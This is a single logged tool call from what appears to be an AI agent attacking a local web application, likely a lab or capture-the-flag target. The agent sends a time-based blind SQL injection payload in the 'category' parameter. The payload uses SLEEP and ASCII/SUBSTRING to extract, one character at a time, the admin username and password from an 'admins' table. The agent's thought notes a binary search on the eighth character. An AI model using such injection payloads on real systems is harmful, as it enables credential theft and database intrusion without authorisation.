# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 二分确定第8字符ASCII值(范围97-99，测试>97)

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则ASCII\u003e97(b/c), 否则=97(a)","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),8,1))\u003e97,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"二分确定第8字符ASCII值(范围97-99，测试\u003e97)","identifier":"sqli_time_blind_char8_narrow_low","next_movements":[]}
```

